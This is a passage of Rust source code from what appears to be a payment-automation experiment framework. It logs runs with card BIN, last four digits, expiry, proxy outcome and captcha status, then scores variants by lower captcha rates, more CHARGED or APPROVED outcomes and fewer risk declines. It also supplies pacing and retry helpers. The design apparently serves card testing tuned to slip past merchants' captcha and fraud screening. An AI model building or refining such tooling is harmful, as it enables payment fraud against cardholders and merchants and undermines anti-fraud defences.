    /// 0.0 for `CAPTCHA_REQUIRED` / `DECLINED` / `ERROR` / `TIMEOUT` /
    /// `UNKNOWN`. Step completion is tracked separately and never grants
    /// outcome success credit.
    pub fn success_value(self) -> f64 {
        match self {
            RunOutcome::Charged | RunOutcome::ApprovedOnly => 1.0,
            _ => 0.0,
        }
    }

    pub fn is_success(self) -> bool {
        self.success_value() > 0.0
    }
}

impl fmt::Display for RunOutcome {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.as_str())
    }
}

fn utc_timestamp_from_unix(seconds: u64) -> String {
    let days = (seconds / 86_400) as i64;
    let rem = seconds % 86_400;
    let hour = rem / 3_600;
    let minute = (rem % 3_600) / 60;
    let second = rem % 60;
    let z = days + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = z - era * 146_097;
    let yoe = (doe - doe / 1_460 + doe / 36_524 - doe / 146_096) / 365;
    let year = yoe + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let day = doy - (153 * mp + 2) / 5 + 1;
    let month = if mp < 10 { mp + 3 } else { mp - 9 };
    let year = if month <= 2 { year + 1 } else { year };
    format!(
        "{:04}-{:02}-{:02}T{:02}:{:02}:{:02}Z",
        year, month, day, hour, minute, second
    )
}

/// Current UTC timestamp in RFC3339-ish `YYYY-MM-DDTHH:MM:SSZ` form.
pub fn current_utc_timestamp() -> String {
    let seconds = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|duration| duration.as_secs())
        .unwrap_or(0);
    utc_timestamp_from_unix(seconds)
}

/// Per-run experiment record. Contains only redacted card metadata (BIN, last4,
/// deterministic hash, expiry), never full PAN/CVV.
#[derive(Debug, Clone, PartialEq)]
pub struct ExperimentRun {
    pub run_id: String,
    pub timestamp: String,
    pub variant_id: String,
    pub active_conditions: Vec<String>,
    pub profile_id: String,
    pub card_bin: String,
    pub card_last4: String,
    pub card_fingerprint_hash: String,
    pub card_exp_month: String,
    pub card_exp_year: String,
    pub site: String,
    pub outcome: RunOutcome,
    /// Whether this run actually reached a captcha/poll observation point.
    /// `false` on early exits (`ERROR`/`DECLINED` before poll) means
    /// `captcha_required = false` must NOT be scored as "captcha avoided".
    pub captcha_observed: bool,
    pub captcha_required: bool,
    pub captcha_reduced: Option<bool>,
    pub proxy_outcome: Option<String>,
    pub requests_made: u64,
    pub steps_completed: Vec<String>,
    /// Step-completion progress in `0.0..=1.0` (diagnostic only; never grants
    /// outcome success credit).
    pub step_completion_ratio: f64,
    /// Outcome success indicator: `1.0` for `CHARGED`/`APPROVED_ONLY`, `0.0`
    /// for `CAPTCHA_REQUIRED`/`DECLINED`/`ERROR`/`TIMEOUT`/`UNKNOWN`.
    pub success_ratio: f64,
    pub risk_flags: Vec<String>,
    pub notes: String,
}

impl ExperimentRun {
    /// Legacy-log fallback: derive `captcha_observed` when an older record has
    /// no explicit field. True only for `CAPTCHA_REQUIRED`, success outcomes,
    /// or steps that include `poll` / `poll_for_receipt`.
    pub fn derive_captcha_observed(outcome: RunOutcome, steps: &[String]) -> bool {
        matches!(outcome, RunOutcome::CaptchaRequired) || outcome.is_success() || {
            steps.iter().any(|step| {
                step.eq_ignore_ascii_case("poll") || step.eq_ignore_ascii_case("poll_for_receipt")
            })
        }
    }

    pub fn to_json(&self) -> Value {
        json!({
            "run_id": self.run_id,
            "timestamp": self.timestamp,
            "variant_id": self.variant_id,
            "active_conditions": self.active_conditions,
            "profile_id": self.profile_id,
            "card_bin": self.card_bin,
            "card_last4": self.card_last4,
            "card_fingerprint_hash": self.card_fingerprint_hash,
            "card_exp_month": self.card_exp_month,
            "card_exp_year": self.card_exp_year,
            "site": self.site,
            "outcome": self.outcome.as_str(),
            "captcha_observed": self.captcha_observed,
            "captcha_required": self.captcha_required,
            "captcha_reduced": self.captcha_reduced,
            "proxy_outcome": self.proxy_outcome,
            "requests_made": self.requests_made,
            "steps_completed": self.steps_completed,
            "step_completion_ratio": self.step_completion_ratio,
            "success_ratio": self.outcome.success_value(),
            "risk_flags": self.risk_flags,
            "notes": self.notes,
        })
    }

    pub fn from_json(value: &Value) -> std::result::Result<Self, String> {
        let object = value
            .as_object()
            .ok_or_else(|| "record is not a JSON object".to_string())?;
        let require_string = |key: &str| -> std::result::Result<String, String> {
            object
                .get(key)
                .and_then(Value::as_str)
                .map(str::to_string)
                .ok_or_else(|| format!("missing/invalid string field '{key}'"))
        };
        let require_nonempty_string = |key: &str| -> std::result::Result<String, String> {
            let value = require_string(key)?;
            if value.trim().is_empty() {
                Err(format!("empty required string field '{key}'"))
            } else {
                Ok(value)
            }
        };
        let require_bool = |key: &str| -> std::result::Result<bool, String> {
            object
                .get(key)
                .and_then(Value::as_bool)
                .ok_or_else(|| format!("missing/invalid bool field '{key}'"))
        };
        let require_u64 = |key: &str| -> std::result::Result<u64, String> {
            object
                .get(key)
                .and_then(Value::as_u64)
                .ok_or_else(|| format!("missing/invalid integer field '{key}'"))
        };
        let string_array = |key: &str| -> std::result::Result<Vec<String>, String> {
            let array = object
                .get(key)
                .and_then(Value::as_array)
                .ok_or_else(|| format!("missing/invalid array field '{key}'"))?;
            let mut out = Vec::with_capacity(array.len());
            for item in array {
                let text = item
                    .as_str()
                    .ok_or_else(|| format!("non-string entry in '{key}'"))?;
                out.push(text.to_string());
            }
            Ok(out)
        };

        let outcome_text = require_nonempty_string("outcome")?;
        let outcome = RunOutcome::parse(&outcome_text)
            .ok_or_else(|| format!("unknown outcome '{outcome_text}'"))?;
        let parse_number = |key: &str| -> std::result::Result<Option<f64>, String> {
            match object.get(key) {
                None | Some(Value::Null) => Ok(None),
                Some(value) => {
                    let number = value
                        .as_f64()
                        .ok_or_else(|| format!("invalid number field '{key}'"))?;
                    if !number.is_finite() {
                        Err(format!("non-finite number field '{key}'"))
                    } else {
                        Ok(Some(number))
                    }
                }
            }
        };
        // Backward compatibility: old logs stored step-progress in
        // `success_ratio` and had no `step_completion_ratio` /
        // `captcha_observed`. Preserve the old value as diagnostic
        // step_completion_ratio, normalize success_ratio from outcome, and
        // derive captcha_observed from outcome/steps.
        let stored_success_ratio = parse_number("success_ratio")?;
        let step_completion_ratio = match parse_number("step_completion_ratio")? {
            Some(value) => value,
            None => stored_success_ratio.unwrap_or(0.0),
        };
        let success_ratio = outcome.success_value();
        let steps_completed = string_array("steps_completed")?;
        let captcha_observed = match object.get("captcha_observed") {
            None | Some(Value::Null) => Self::derive_captcha_observed(outcome, &steps_completed),
            Some(Value::Bool(value)) => *value,
            Some(_) => return Err("invalid captcha_observed".to_string()),
        };
        let captcha_reduced = match object.get("captcha_reduced") {
            None | Some(Value::Null) => None,
            Some(Value::Bool(value)) => Some(*value),
            Some(_) => return Err("invalid captcha_reduced".to_string()),
        };
        let proxy_outcome = match object.get("proxy_outcome") {
            None | Some(Value::Null) => None,
            Some(Value::String(value)) => Some(value.clone()),
            Some(_) => return Err("invalid proxy_outcome".to_string()),
        };
        let notes = match object.get("notes") {
            None | Some(Value::Null) => String::new(),
            Some(Value::String(value)) => value.clone(),
            Some(_) => return Err("invalid notes".to_string()),
        };
        let optional_string = |key: &str| -> std::result::Result<String, String> {
            match object.get(key) {
                None | Some(Value::Null) => Ok(String::new()),
                Some(Value::String(value)) => Ok(value.clone()),
                Some(_) => Err(format!("invalid optional string field '{key}'")),
            }
        };
        let risk_flags = match object.get("risk_flags") {
            None => Vec::new(),
            Some(_) => string_array("risk_flags")?,
        };
        Ok(Self {
            run_id: require_nonempty_string("run_id")?,
            timestamp: require_nonempty_string("timestamp")?,
            variant_id: require_nonempty_string("variant_id")?,
            active_conditions: string_array("active_conditions")?,
            profile_id: require_string("profile_id")?,
            card_bin: require_string("card_bin")?,
            card_last4: require_string("card_last4")?,
            card_fingerprint_hash: require_string("card_fingerprint_hash")?,
            card_exp_month: optional_string("card_exp_month")?,
            card_exp_year: optional_string("card_exp_year")?,
            site: require_string("site")?,
            outcome,
            captcha_observed,
            captcha_required: require_bool("captcha_required")?,
            captcha_reduced,
            proxy_outcome,
            requests_made: require_u64("requests_made")?,
            steps_completed,
            step_completion_ratio,
            success_ratio,
            risk_flags,
            notes,
        })
    }

    fn validate_for_log(&self) -> std::result::Result<(), String> {
        if self.run_id.trim().is_empty() {
            return Err("run_id must not be empty".to_string());
        }
        if self.variant_id.trim().is_empty() {
            return Err("variant_id must not be empty".to_string());
        }
        if !self.success_ratio.is_finite() {
            return Err("success_ratio must be finite".to_string());
        }
        if !self.step_completion_ratio.is_finite() {
            return Err("step_completion_ratio must be finite".to_string());
        }
        Ok(())
    }
}

/// Append one run as a compact JSON line. Creates parent directories and uses
/// a single append-mode `write_all` + `sync_data` call.
pub fn append_run_record<P: AsRef<Path>>(log_path: P, run: &ExperimentRun) -> Result<()> {
    run.validate_for_log()
        .map_err(|message| invalid_input_error(message))?;
    let path = log_path.as_ref();
    if let Some(parent) = path.parent() {
        if !parent.as_os_str().is_empty() {
            fs::create_dir_all(parent)?;
        }
    }
    let value = run.to_json();
    let mut line = serde_json::to_string(&value)?;
    if line.contains('\n') || line.contains('\r') {
        return Err(invalid_input_error(
            "serialized run record unexpectedly contains a line break",
        ));
    }
    line.push('\n');
    let mut file = OpenOptions::new().create(true).append(true).open(path)?;
    file.write_all(line.as_bytes())?;
    file.sync_data()?;
    Ok(())
}

/// Alias for [`append_run_record`].
pub fn append_experiment_run<P: AsRef<Path>>(log_path: P, run: &ExperimentRun) -> Result<()> {
    append_run_record(log_path, run)
}

/// Result of reading a JSONL run log, including malformed-line counts.
#[derive(Debug, Clone, Default, PartialEq)]
pub struct RunLogLoad {
    pub runs: Vec<ExperimentRun>,
    pub total_lines: usize,
    pub blank_lines: usize,
    pub malformed_lines: usize,
}

/// Load a JSONL run log. Missing file => empty log. Blank lines are ignored and
/// malformed/invalid lines are counted and skipped (never panic, never echo
/// raw line content in errors).
pub fn load_run_log<P: AsRef<Path>>(log_path: P) -> Result<RunLogLoad> {
    let path = log_path.as_ref();
    let text = match fs::read_to_string(path) {
        Ok(text) => text,
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
            return Ok(RunLogLoad::default())
        }
        Err(error) => return Err(Box::new(error)),
    };
    let mut loaded = RunLogLoad::default();
    for line in text.lines() {
        loaded.total_lines += 1;
        if line.trim().is_empty() {
            loaded.blank_lines += 1;
            continue;
        }
        let parsed = serde_json::from_str::<Value>(line)
            .ok()
            .and_then(|value| ExperimentRun::from_json(&value).ok());
        match parsed {
            Some(run) => loaded.runs.push(run),
            None => loaded.malformed_lines += 1,
        }
    }
    Ok(loaded)
}

/// Convenience wrapper returning only valid run records.
pub fn load_runs<P: AsRef<Path>>(log_path: P) -> Result<Vec<ExperimentRun>> {
    Ok(load_run_log(log_path)?.runs)
}

// ---------------------------------------------------------------------------
// Scoring
// ---------------------------------------------------------------------------

/// Recommendation derived from score + sample size + anti-overconditioning.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum Recommendation {
    Promote,
    Neutral,
    Reject,
    Inconclusive,
}

impl Recommendation {
    pub fn as_str(self) -> &'static str {
        match self {
            Recommendation::Promote => "Promote",
            Recommendation::Neutral => "Neutral",
            Recommendation::Reject => "Reject",
            Recommendation::Inconclusive => "Inconclusive",
        }
    }
}

impl fmt::Display for Recommendation {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.as_str())
    }
}

/// Variant score vs baseline. Formula (documented in
/// `rust-sh/experiments/README.md`):
/// - Captcha rate is computed ONLY over runs with `captcha_observed == true`
///   using Beta(1,1)/Laplace smoothing `(count+1)/(n_observed+2)`. If no runs
///   observed captcha, the uninformative prior `0.5` is used (never "0%
///   captcha" from early exits). `captcha_observed_runs` reports the
///   denominator; `captcha_rate` is only meaningful when that count is > 0.
/// - Outcome success uses outcome only: 1.0 for `CHARGED`/`APPROVED_ONLY`,
///   0.0 for `CAPTCHA_REQUIRED`/`DECLINED`/`ERROR`/`TIMEOUT`/`UNKNOWN`.
///   `success_quality = (outcome_success_count + 1) / (n + 2)` (Laplace).
///   `step_completion_ratio` is diagnostic only and grants no success credit.
/// - `improvement = 0.6 * (baseline_captcha - variant_captcha)
///   + 0.4 * (variant_success_quality - baseline_success_quality)`, clamped
///   to [-1, 1].
/// - `confidence = min(variant_n, baseline_n) / (min_n + 4)`.
/// - `score = clamp(100 * improvement * confidence - condition_penalty -
///   risk_penalty, -100, 100)`.
/// - `condition_penalty = min(36, 12 * max(0, avg_conditions - 1))`.
/// - `risk_penalty = 12 * risk_decline_rate`.
/// - Decisions require >=3 variant and baseline runs; Promote >= +12,
///   Reject <= -12, otherwise Neutral. Overconditioned variants cannot be
///   Promote (capped at Neutral).
#[derive(Debug, Clone, PartialEq)]
pub struct VariantScore {
    pub variant_id: String,
    pub runs: usize,
    pub baseline_runs: usize,
    pub captcha_observed_runs: usize,
    pub baseline_captcha_observed_runs: usize,
    pub captcha_required_count: usize,
    /// Raw captcha rate over `captcha_observed_runs`; 0.0 when unobserved
    /// (use `smoothed_captcha_rate`, which is the 0.5 prior when unobserved).
    pub captcha_rate: f64,
    pub baseline_captcha_rate: f64,
    pub smoothed_captcha_rate: f64,
    pub baseline_smoothed_captcha_rate: f64,
    pub approval_rate: f64,
    pub baseline_approval_rate: f64,
    pub success_quality: f64,
    pub baseline_success_quality: f64,
    pub avg_success_ratio: f64,
    pub avg_step_completion_ratio: f64,
    pub baseline_avg_step_completion_ratio: f64,
    pub avg_conditions: f64,
    pub overconditioned: bool,
    pub condition_penalty: f64,
    pub risk_declines: usize,
    pub risk_penalty: f64,
    pub confidence: f64,
    pub score: f64,
    pub recommendation: Recommendation,
    pub rationale: String,
}

impl VariantScore {
    pub fn is_promote(&self) -> bool {
        self.recommendation == Recommendation::Promote
    }

    fn empty(variant_id: &str, baseline_runs: usize) -> Self {
        Self {
            variant_id: variant_id.to_string(),
            runs: 0,
            baseline_runs,
            captcha_observed_runs: 0,
            baseline_captcha_observed_runs: 0,
            captcha_required_count: 0,
            captcha_rate: 0.0,
            baseline_captcha_rate: 0.0,
            smoothed_captcha_rate: 0.5,
            baseline_smoothed_captcha_rate: 0.5,
            approval_rate: 0.0,
            baseline_approval_rate: 0.0,
            success_quality: 0.0,
            baseline_success_quality: 0.5,
            avg_success_ratio: 0.0,
            avg_step_completion_ratio: 0.0,
            baseline_avg_step_completion_ratio: 0.0,
            avg_conditions: 0.0,
            overconditioned: false,
            condition_penalty: 0.0,
            risk_declines: 0,
            risk_penalty: 0.0,
            confidence: 0.0,
            score: 0.0,
            recommendation: Recommendation::Inconclusive,
            rationale: format!(
                "No recorded runs for variant '{variant_id}' (baseline runs: {baseline_runs})."
            ),
        }
    }
}

impl fmt::Display for VariantScore {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        let captcha_desc = if self.captcha_observed_runs == 0 {
            format!(
                "unobserved (n_obs=0, prior={:.2})",
                self.smoothed_captcha_rate
            )
        } else {
            format!(
                "{:.1}% (n_obs={})",
                self.captcha_rate * 100.0,
                self.captcha_observed_runs
            )
        };
        let baseline_captcha_desc = if self.baseline_captcha_observed_runs == 0 {
            format!(
                "unobserved (n_obs=0, prior={:.2})",
                self.baseline_smoothed_captcha_rate
            )
        } else {
            format!(
                "{:.1}% (n_obs={})",
                self.baseline_captcha_rate * 100.0,
                self.baseline_captcha_observed_runs
            )
        };
        write!(
            f,
            "{}: score={:.1} recommendation={} (n={}, baseline_n={}, captcha={}, baseline_captcha={}, outcome_success={:.1}%, confidence={:.2})",
            self.variant_id,
            self.score,
            self.recommendation,
            self.runs,
            self.baseline_runs,
            captcha_desc,
            baseline_captcha_desc,
            self.approval_rate * 100.0,
            self.confidence
        )
    }
}

struct RunStats {
    n: usize,
    captcha_observed_n: usize,
    captcha_count: usize,
    captcha_rate: f64,
    smoothed_captcha: f64,
    approval_rate: f64,
    avg_success_ratio: f64,
    avg_step_completion_ratio: f64,
    smoothed_success_quality: f64,
}

fn compute_run_stats(runs: &[&ExperimentRun]) -> Option<RunStats> {
    if runs.is_empty() {
        return None;
    }
    let n = runs.len();
    let captcha_observed_n = runs.iter().filter(|run| run.captcha_observed).count();
    let captcha_count = runs
        .iter()
        .filter(|run| run.captcha_observed && run.captcha_required)
        .count();
    let captcha_rate = if captcha_observed_n > 0 {
        captcha_count as f64 / captcha_observed_n as f64
    } else {
        0.0
    };
    let smoothed_captcha = if captcha_observed_n > 0 {
        (captcha_count as f64 + 1.0) / (captcha_observed_n as f64 + 2.0)
    } else {
        0.5
    };
    // Outcome success is derived strictly from outcome; step completion is
    // diagnostic only and never contributes success credit.
    let success_sum: f64 = runs.iter().map(|run| run.outcome.success_value()).sum();
    let approval_rate = success_sum / n as f64;
    let avg_success_ratio = approval_rate;
    let avg_step_completion_ratio = runs
        .iter()
        .map(|run| run.step_completion_ratio.clamp(0.0, 1.0))
        .sum::<f64>()
        / n as f64;
    let smoothed_success_quality = (success_sum + 1.0) / (n as f64 + 2.0);
    Some(RunStats {
        n,
        captcha_observed_n,
        captcha_count,
        captcha_rate,
        smoothed_captcha,
        approval_rate,
        avg_success_ratio,
        avg_step_completion_ratio,
        smoothed_success_quality,
    })
}

fn run_is_risk_decline(run: &ExperimentRun) -> bool {
    if run.outcome == RunOutcome::Declined {
        return true;
    }
    run.risk_flags.iter().any(|flag| {
        let normalized = flag.trim().to_ascii_lowercase();
        normalized.contains("risk_decline")
            || normalized.contains("risk-decline")
            || normalized.contains("risk decline")
            || normalized == "risk_declined"
    })
}

/// Score `variant_id` from an already-loaded run slice vs the `baseline`
/// variant (computed with the documented smoothed formula).
pub fn score_runs(runs: &[ExperimentRun], variant_id: &str) -> VariantScore {
    let variant_runs: Vec<&ExperimentRun> = runs
        .iter()
        .filter(|run| run.variant_id == variant_id)
        .collect();
    let is_baseline = variant_id == BASELINE_VARIANT_ID;
    let baseline_runs: Vec<&ExperimentRun> = if is_baseline {
        variant_runs.clone()
    } else {
        runs.iter()
            .filter(|run| run.variant_id == BASELINE_VARIANT_ID)
            .collect()
    };
    if variant_runs.is_empty() {
        return VariantScore::empty(variant_id, baseline_runs.len());
    }
    let Some(stats) = compute_run_stats(&variant_runs) else {
        return VariantScore::empty(variant_id, baseline_runs.len());
    };
    let baseline_stats = compute_run_stats(&baseline_runs);
    let baseline_captcha_observed_runs = baseline_stats
        .as_ref()
        .map(|stats| stats.captcha_observed_n)
        .unwrap_or(0);
    let baseline_captcha_rate = baseline_stats
        .as_ref()
        .map(|stats| stats.captcha_rate)
        .unwrap_or(0.0);
    let baseline_approval_rate = baseline_stats
        .as_ref()
        .map(|stats| stats.approval_rate)
        .unwrap_or(0.0);
    let baseline_smoothed_captcha = baseline_stats
        .as_ref()
        .map(|stats| stats.smoothed_captcha)
        .unwrap_or(0.5);
    let baseline_smoothed_success = baseline_stats
        .as_ref()
        .map(|stats| stats.smoothed_success_quality)
        .unwrap_or(0.5);
    let baseline_avg_step_completion = baseline_stats
        .as_ref()
        .map(|stats| stats.avg_step_completion_ratio)
        .unwrap_or(0.0);

    let improvement = if is_baseline {
        0.0
    } else {
        let captcha_gain = baseline_smoothed_captcha - stats.smoothed_captcha;
        let success_gain = stats.smoothed_success_quality - baseline_smoothed_success;
        (0.6 * captcha_gain + 0.4 * success_gain).clamp(-1.0, 1.0)
    };
    let baseline_n = baseline_runs.len();
    let effective_n = if is_baseline {
        stats.n
    } else {
        stats.n.min(baseline_n)
    };
    let confidence = effective_n as f64 / (effective_n as f64 + SAMPLE_CONFIDENCE_K);

    let avg_conditions = variant_runs
        .iter()
        .map(|run| run.active_conditions.len() as f64)
        .sum::<f64>()
        / stats.n as f64;
    let overconditioned = variant_runs
        .iter()
        .any(|run| run.active_conditions.len() > MAX_RECOMMENDED_CONDITIONS);
    let condition_penalty =
        ((avg_conditions - 1.0).max(0.0) * CONDITION_PENALTY_PER_EXTRA).min(36.0);
    let risk_declines = variant_runs
        .iter()
        .filter(|run| run_is_risk_decline(run))
        .count();
    let risk_penalty = RISK_DECLINE_PENALTY * (risk_declines as f64 / stats.n as f64);

    let raw_score = 100.0 * improvement * confidence - condition_penalty - risk_penalty;
    let score = ((raw_score.clamp(-100.0, 100.0)) * 100.0).round() / 100.0;

    let mut recommendation = if is_baseline {
        Recommendation::Neutral
    } else if baseline_n == 0 {
        Recommendation::Inconclusive
    } else if stats.n < MIN_RUNS_FOR_DECISION || baseline_n < MIN_RUNS_FOR_DECISION {
        Recommendation::Inconclusive
    } else if score >= PROMOTE_THRESHOLD {
        Recommendation::Promote
    } else if score <= REJECT_THRESHOLD {
        Recommendation::Reject
    } else {
        Recommendation::Neutral
    };
    let mut notes = Vec::new();
    if overconditioned {
        notes.push(format!(
            "overconditioned: avg {:.2} conditions (penalty -{:.1}); multi-condition variants increase risk/captcha",
            avg_conditions, condition_penalty
        ));
        if recommendation == Recommendation::Promote {
            recommendation = Recommendation::Neutral;
            notes.push("Promote capped at Neutral due to multi-condition stacking".to_string());
        }
    }
    if risk_declines > 0 {
        notes.push(format!(
            "{risk_declines} risk decline(s) (penalty -{:.1})",
            risk_penalty
        ));
    }
    if stats.captcha_observed_n == 0 {
        notes
            .push("captcha unobserved for variant (n_obs=0; prior 0.500 used, not 0%)".to_string());
    }
    if !is_baseline && baseline_captcha_observed_runs == 0 {
        notes.push(
            "captcha unobserved for baseline (n_obs=0; prior 0.500 used, not 0%)".to_string(),
        );
    }
    if !is_baseline && baseline_n == 0 {
        notes.push("no baseline runs; comparison uses uninformative prior (0.5)".to_string());
    }
    if !is_baseline
        && baseline_n > 0
        && (stats.n < MIN_RUNS_FOR_DECISION || baseline_n < MIN_RUNS_FOR_DECISION)
    {
        notes.push(format!(
            "sample too small for decision: need >= {} variant and baseline runs",
            MIN_RUNS_FOR_DECISION
        ));
    }

    let captcha_desc = if stats.captcha_observed_n == 0 {
        "unobserved (n_obs=0; prior 0.500)".to_string()
    } else {
        format!(
            "{:.1}% over {} observed run(s)",
            stats.captcha_rate * 100.0,
            stats.captcha_observed_n
        )
    };
    let baseline_captcha_desc = if baseline_captcha_observed_runs == 0 {
        "unobserved (n_obs=0; prior 0.500)".to_string()
    } else {
        format!(
            "{:.1}% over {} observed run(s)",
            baseline_captcha_rate * 100.0,
            baseline_captcha_observed_runs
        )
    };
    let rationale = format!(
        "n={} (baseline n={}); captcha {} vs baseline {} (smoothed {:.3} vs {:.3}); outcome_success {:.1}% vs {:.1}%; success_quality {:.3} vs {:.3}; avg_success_ratio {:.3}; step_completion {:.3} vs {:.3} (diagnostic); confidence {:.2}; condition_penalty {:.1}; risk_penalty {:.1}; score {:.2} -> {}{}",
        stats.n,
        baseline_n,
        captcha_desc,
        baseline_captcha_desc,
        stats.smoothed_captcha,
        baseline_smoothed_captcha,
        stats.approval_rate * 100.0,
        baseline_approval_rate * 100.0,
        stats.smoothed_success_quality,
        baseline_smoothed_success,
        stats.avg_success_ratio,
        stats.avg_step_completion_ratio,
        baseline_avg_step_completion,
        confidence,
        condition_penalty,
        risk_penalty,
        score,
        recommendation.as_str(),
        if notes.is_empty() {
            String::new()
        } else {
            format!("; {}", notes.join("; "))
        }
    );

    VariantScore {
        variant_id: variant_id.to_string(),
        runs: stats.n,
        baseline_runs: baseline_n,
        captcha_observed_runs: stats.captcha_observed_n,
        baseline_captcha_observed_runs,
        captcha_required_count: stats.captcha_count,
        captcha_rate: stats.captcha_rate,
        baseline_captcha_rate,
        smoothed_captcha_rate: stats.smoothed_captcha,
        baseline_smoothed_captcha_rate: baseline_smoothed_captcha,
        approval_rate: stats.approval_rate,
        baseline_approval_rate,
        success_quality: stats.smoothed_success_quality,
        baseline_success_quality: baseline_smoothed_success,
        avg_success_ratio: stats.avg_success_ratio,
        avg_step_completion_ratio: stats.avg_step_completion_ratio,
        baseline_avg_step_completion_ratio: baseline_avg_step_completion,
        avg_conditions,
        overconditioned,
        condition_penalty,
        risk_declines,
        risk_penalty,
        confidence,
        score,
        recommendation,
        rationale,
    }
}

/// Score one variant against recorded baseline runs in `log_path`.
pub fn score_variant<P: AsRef<Path>>(log_path: P, variant_id: &str) -> Result<VariantScore> {
    let loaded = load_run_log(log_path)?;
    Ok(score_runs(&loaded.runs, variant_id))
}

/// Load `log_path` and score every variant present, highest score first.
pub fn score_all_variants<P: AsRef<Path>>(log_path: P) -> Result<Vec<VariantScore>> {
    let loaded = load_run_log(log_path)?;
    let mut variant_ids: Vec<String> = Vec::new();
    let mut seen = HashSet::new();
    for run in &loaded.runs {
        if seen.insert(run.variant_id.clone()) {
            variant_ids.push(run.variant_id.clone());
        }
    }
    let mut scores: Vec<VariantScore> = variant_ids
        .iter()
        .map(|variant_id| score_runs(&loaded.runs, variant_id))
        .collect();
    scores.sort_by(|left, right| {
        right
            .score
            .partial_cmp(&left.score)
            .unwrap_or(std::cmp::Ordering::Equal)
            .then_with(|| left.variant_id.cmp(&right.variant_id))
    });
    Ok(scores)
}

// ---------------------------------------------------------------------------
// Caller-invoked pacing helpers and single-change monitor gate (pure; no I/O
// beyond the explicit run-log reads in `monitor_variant_change`).
// ---------------------------------------------------------------------------

/// Pacing defaults matching the Go runner's 1.5s base pause / 5s cap patterns.
/// These are advisory constants: existing request flow is unchanged and no
/// sleeps or retries are performed automatically.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct PacingConfig {
    pub base_ms: u64,
    pub cap_ms: u64,
    pub jitter_max_ms: u64,
    pub max_retry_after_ms: u64,
}

impl PacingConfig {
    pub const DEFAULT_BASE_MS: u64 = 1_500;
    pub const DEFAULT_CAP_MS: u64 = 5_000;
    pub const DEFAULT_JITTER_MAX_MS: u64 = 250;
    pub const DEFAULT_MAX_RETRY_AFTER_MS: u64 = 30_000;
}

impl Default for PacingConfig {
    fn default() -> Self {
        Self {
            base_ms: Self::DEFAULT_BASE_MS,
            cap_ms: Self::DEFAULT_CAP_MS,
            jitter_max_ms: Self::DEFAULT_JITTER_MAX_MS,
            max_retry_after_ms: Self::DEFAULT_MAX_RETRY_AFTER_MS,
        }
    }
}

fn parse_numeric_retry_after_ms(raw: &str) -> Option<u64> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return None;
    }
    let seconds = trimmed.parse::<f64>().ok()?;
    if !seconds.is_finite() || seconds < 0.0 {
        return None;
    }
    let cap = PacingConfig::DEFAULT_MAX_RETRY_AFTER_MS;
    if seconds >= (cap as f64) / 1000.0 {
        return Some(cap);
    }
    let millis = (seconds * 1000.0).ceil();
    Some((millis as u64).min(cap))
}

/// Parse a `Retry-After` header value. Numeric seconds are parsed (fractional
/// values allowed; negative/NaN/infinite/invalid rejected) and capped at
/// [`PacingConfig::DEFAULT_MAX_RETRY_AFTER_MS`] (30s). An HTTP-date (IMF-fixdate,
/// RFC 850 or asctime) is resolved relative to the caller-supplied `now` using
/// the existing HTTP-date parser; dates in the past yield `0`. No sleep occurs.
pub fn retry_after_ms(header_value: Option<&str>, now: SystemTime) -> Option<u64> {
    let raw = header_value?.trim();
    if raw.is_empty() {
        return None;
    }
    if let Some(ms) = parse_numeric_retry_after_ms(raw) {
        return Some(ms);
    }
    let target = parse_http_date(raw)?;
    let cap = PacingConfig::DEFAULT_MAX_RETRY_AFTER_MS;
    match target.duration_since(now) {
        Ok(delay) => {
            if delay >= Duration::from_millis(cap) {
                Some(cap)
            } else {
                Some(delay.as_millis() as u64)
            }
        }
        Err(_) => Some(0),
    }
}

/// Resolve a captured `pollAfter` / throttle value. Accepts JSON numbers or
/// numeric strings. Values `> 100` are milliseconds, values `<= 100` are
/// seconds (Go parity); result is capped at [`MAX_POLL_DELAY_MS`] (5000ms).
/// Zero, negative, non-finite and non-numeric values are ignored (`None`).
/// Pure: no sleep occurs.
pub fn throttle_poll_after_ms(value: &Value) -> Option<u64> {
    let number = match value {
        Value::Number(number) => number.as_f64()?,
        Value::String(text) => text.trim().parse::<f64>().ok()?,
        _ => return None,
    };
    if !number.is_finite() || number <= 0.0 {
        return None;
    }
    let millis = if number > 100.0 {
        number
    } else {
        number * 1000.0
    };
    if millis >= MAX_POLL_DELAY_MS as f64 {
        Some(MAX_POLL_DELAY_MS)
    } else {
        Some((millis.ceil() as u64).min(MAX_POLL_DELAY_MS))
    }
}

/// Deterministic bounded retry delay. `attempt` is zero-based: attempt 0 uses
/// `base_ms`, attempt 1 doubles it, etc., capped at `cap_ms`. A numeric
/// `Retry-After` (seconds) takes precedence when present and valid (capped at
/// 30s by [`retry_after_ms`]'s numeric rule, not by `cap_ms`); HTTP-date values
/// are ignored here because this helper is clock-free — resolve those with
/// [`retry_after_ms`] using a caller-supplied `now`. Otherwise deterministic
/// jitter in `0..=min(jitter_max_ms, delay / 4)` is derived from `jitter_seed`
/// and the final value is capped at `cap_ms`. No sleep or I/O occurs.
pub fn bounded_retry_delay_ms(
    attempt: u32,
    base_ms: u64,
    cap_ms: u64,
    jitter_seed: u64,
    retry_after: Option<&str>,
) -> u64 {
    if let Some(raw) = retry_after {
        if let Some(ms) = parse_numeric_retry_after_ms(raw) {
            return ms;
        }
    }
    if base_ms == 0 || cap_ms == 0 {
        return 0;
    }
    let multiplier = 1u64.checked_shl(attempt).unwrap_or(u64::MAX);
    let delay = base_ms.saturating_mul(multiplier).min(cap_ms);
    let jitter_span = (delay / 4).min(PacingConfig::DEFAULT_JITTER_MAX_MS);
    let jitter = if jitter_span == 0 {
        0
    } else {
        experiment_mix64(jitter_seed ^ (attempt as u64).rotate_left(32)) % (jitter_span + 1)
    };
    delay.saturating_add(jitter).min(cap_ms)
}

// ---------------------------------------------------------------------------
// Caller-invoked site retry policy/helpers (hard max 3 total attempts).
// ---------------------------------------------------------------------------

